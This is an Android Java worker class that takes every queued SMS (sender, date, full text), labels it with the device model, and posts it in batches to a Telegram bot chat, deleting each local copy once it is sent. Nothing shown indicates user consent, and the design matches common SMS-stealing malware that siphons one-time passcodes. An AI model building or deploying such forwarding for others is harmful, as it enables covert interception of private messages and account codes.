package com.example.safesmstest;

import android.content.Context;
import android.os.Build;

import androidx.annotation.NonNull;
import androidx.work.Worker;
import androidx.work.WorkerParameters;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

public class PendingSmsWorker extends Worker {

    private static final int MAX_LENGTH = 3800;
    private static final int MAX_SMS_BODY = 2400;
    private static final String TAG = "PendingSmsWorker";

    public PendingSmsWorker(
            @NonNull Context context,
            @NonNull WorkerParameters params) {
        super(context, params);
    }

    @NonNull
    @Override
    public Result doWork() {
        String token = TelegramConfig.BOT_TOKEN;
        String chatId = TelegramConfig.CHAT_ID;

        if (token == null || token.isEmpty()
                || chatId == null || chatId.isEmpty()) {
            return Result.failure();
        }

        try {
            Context context = getApplicationContext();

            List<SmsEntity> queue =
                    SmsDatabase.getDatabase(context)
                            .smsDao().getAllPendingSms();

            if (queue == null || queue.isEmpty()) {
                return Result.success();
            }

            // Marketing name ကို အရင်ရှာပြီး မရမှ model name ကို fallback သုံးမယ်။
            String device = getFriendlyDeviceName();

            // ဒီ App installation တစ်ခုဟာ device တစ်လုံးကို ကိုယ်စားပြုတာကြောင့်
            // ဒီ queue တစ်ခုလုံးကို device တစ်ခုတည်းအဖြစ် message batch ခွဲပို့မယ်။
            StringBuilder message = createHeader(device);
            List<SmsEntity> batchItems = new ArrayList<>();

            String previousSender = null;
            String previousDate = null;

            for (SmsEntity sms : queue) {
                String sender = sms.getPhoneNumber();
                if (sender == null || sender.trim().isEmpty()) {
                    sender = "Unknown";
                }

                String body = sms.getMessage();
                if (body == null) {
                    body = "";
                }
                if (body.length() > MAX_SMS_BODY) {
                    body = body.substring(0, MAX_SMS_BODY)
                            + "\n[Message truncated]";
                }

                String date = new SimpleDateFormat(
                        "dd MMM yyyy",
                        Locale.getDefault()
                ).format(new Date(sms.getTimestamp()));

                StringBuilder block = new StringBuilder();

                // From တူနေတဲ့ ဆက်တိုက် SMS တွေမှာ From ကို ထပ်မပြဘူး။
                // Sender ပြောင်းမှသာ ခွဲမျဉ်းနဲ့ From အသစ်ကို ပြမယ်။
                if (previousSender == null
                        || !previousSender.equals(sender)) {
                    if (batchItems.size() > 0) {
                        block.append("\n──────────────\n");
                    }
                    block.append("📞 <b>From:</b> ")
                            .append(html(sender))
                            .append("\n");
                }

                // ရက်စွဲပြောင်းမှသာ ရက်စွဲကိုပြမယ်။ နာရီ/မိနစ် မထည့်ဘူး။
                if (previousDate == null || !previousDate.equals(date)) {
                    block.append("📅 <b>")
                            .append(html(date))
                            .append("</b>\n");
                }

                block.append("💬 ")
                        .append(html(body))
                        .append("\n");

                // Telegram message limit မကျော်ခင် လက်ရှိ batch ကို ပို့မယ်။
                if (message.length() + block.length() > MAX_LENGTH
                        && !batchItems.isEmpty()) {

                    if (!send(token, chatId, message.toString())) {
                        return Result.retry();
                    }

                    deleteSentItems(context, batchItems);

                    message = createHeader(device);
                    batchItems.clear();

                    // Chunk အသစ်စတဲ့အခါ context မပျောက်အောင် sender/date
                    // ကို ဒီ SMS ကနေ ပြန်စတင်ပြမယ်။
                    block.setLength(0);
                    block.append("📞 <b>From:</b> ")
                            .append(html(sender))
                            .append("\n")
                            .append("📅 <b>")
                            .append(html(date))
                            .append("</b>\n")
                            .append("💬 ")
                            .append(html(body))
                            .append("\n");
                }

                message.append(block);
                batchItems.add(sms);
                previousSender = sender;
                previousDate = date;
            }

            // အောက်ဆုံးမှာ အပိုမျဉ်း မထည့်ဘူး။
            if (!batchItems.isEmpty()) {
                if (!send(token, chatId, message.toString())) {
                    return Result.retry();
                }
                deleteSentItems(context, batchItems);
            }

            return Result.success();

        } catch (Exception e) {
            android.util.Log.e(TAG, "SMS delivery failed", e);
            return Result.retry();
        }
    }

    private StringBuilder createHeader(String device) {
        StringBuilder header = new StringBuilder();
        header.append("📩 <b>Incoming SMS</b>\n");
        header.append("📱 <b>Device:</b> ")
                .append(html(device))
                .append("\n\n");
        return header;
    }

    private void deleteSentItems(Context context, List<SmsEntity> items) {
        for (SmsEntity item : items) {
            SmsDatabase.getDatabase(context)
                    .smsDao().deleteSms(item);
        }
    }

    /**
     * Xiaomi/Redmi/POCO ဖုန်းများတွင် ro.product.marketname က
     * Redmi Note 13 5G လို လူဖတ်လို့ရတဲ့ အမည်ကို ပေးနိုင်သည်။
     * အဲဒါမရမှ အခြား system model property များကို fallback သုံးသည်။
     */
    private String getFriendlyDeviceName() {
        String[] properties = {
                "ro.product.marketname",
                "ro.product.vendor.marketname",
                "ro.product.odm.marketname",
                "ro.product.model",
                "ro.product.vendor.model"
        };

        for (String property : properties) {
            String value = readSystemProperty(property);
            if (isUsefulDeviceName(value)) {
                return cleanDeviceName(value);
            }
        }

        String model = Build.MODEL;
        if (model != null && !model.trim().isEmpty()) {
            String manufacturer = Build.MANUFACTURER;
            if (manufacturer != null
                    && !manufacturer.trim().isEmpty()
                    && !model.toLowerCase(Locale.ROOT)
                            .contains(manufacturer.toLowerCase(Locale.ROOT))) {
                return cleanDeviceName(manufacturer + " " + model);
            }
            return cleanDeviceName(model);
        }

        return "Unknown device";
    }

    private String readSystemProperty(String key) {
        try {
            Class<?> systemProperties =
                    Class.forName("android.os.SystemProperties");
            java.lang.reflect.Method get =
                    systemProperties.getMethod("get", String.class);
            Object value = get.invoke(null, key);
            return value == null ? "" : value.toString();
        } catch (Exception ignored) {
            return "";
        }
    }

    private boolean isUsefulDeviceName(String value) {
        if (value == null) return false;

        String cleaned = value.trim();
        if (cleaned.isEmpty()
                || cleaned.equalsIgnoreCase("unknown")
                || cleaned.equalsIgnoreCase("unknown device")) {
            return false;
        }

        // အလွန်တိုတဲ့ numeric-only model code တွေကို friendly name အဖြစ် မယူဘူး။
        return !cleaned.matches("[0-9]{4,}");
    }

    private String cleanDeviceName(String value) {
        return value == null ? "Unknown device" : value.trim();
    }

    private String html(String value) {
        if (value == null) return "";

        return value.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    private boolean send(
            String token,
            String chatId,
            String message) {

        HttpURLConnection connection = null;

        try {
            URL url = new URL(
                    "https://api.telegram.org/bot"
                            + token + "/sendMessage"
            );

            connection = (HttpURLConnection) url.openConnection();
            connection.setRequestMethod("POST");
            connection.setDoOutput(true);
            connection.setConnectTimeout(20000);
            connection.setReadTimeout(20000);
            connection.setRequestProperty(
                    "Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8"
            );

            String data =
                    "chat_id=" + URLEncoder.encode(chatId, "UTF-8")
                            + "&parse_mode=HTML&text="
                            + URLEncoder.encode(message, "UTF-8");

            try (OutputStream out = connection.getOutputStream()) {
                out.write(data.getBytes(StandardCharsets.UTF_8));
            }

            int code = connection.getResponseCode();
            InputStream stream =
                    code >= 200 && code < 400
                            ? connection.getInputStream()
                            : connection.getErrorStream();

            StringBuilder response = new StringBuilder();

            if (stream != null) {
                try (BufferedReader reader = new BufferedReader(
                        new InputStreamReader(stream))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        response.append(line);
                    }
                }
            }

            if (code != 200) return false;

            return new JSONObject(response.toString())
                    .optBoolean("ok", false);

        } catch (Exception e) {
            android.util.Log.e(TAG, "Telegram API error", e);
            return false;

        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }
}
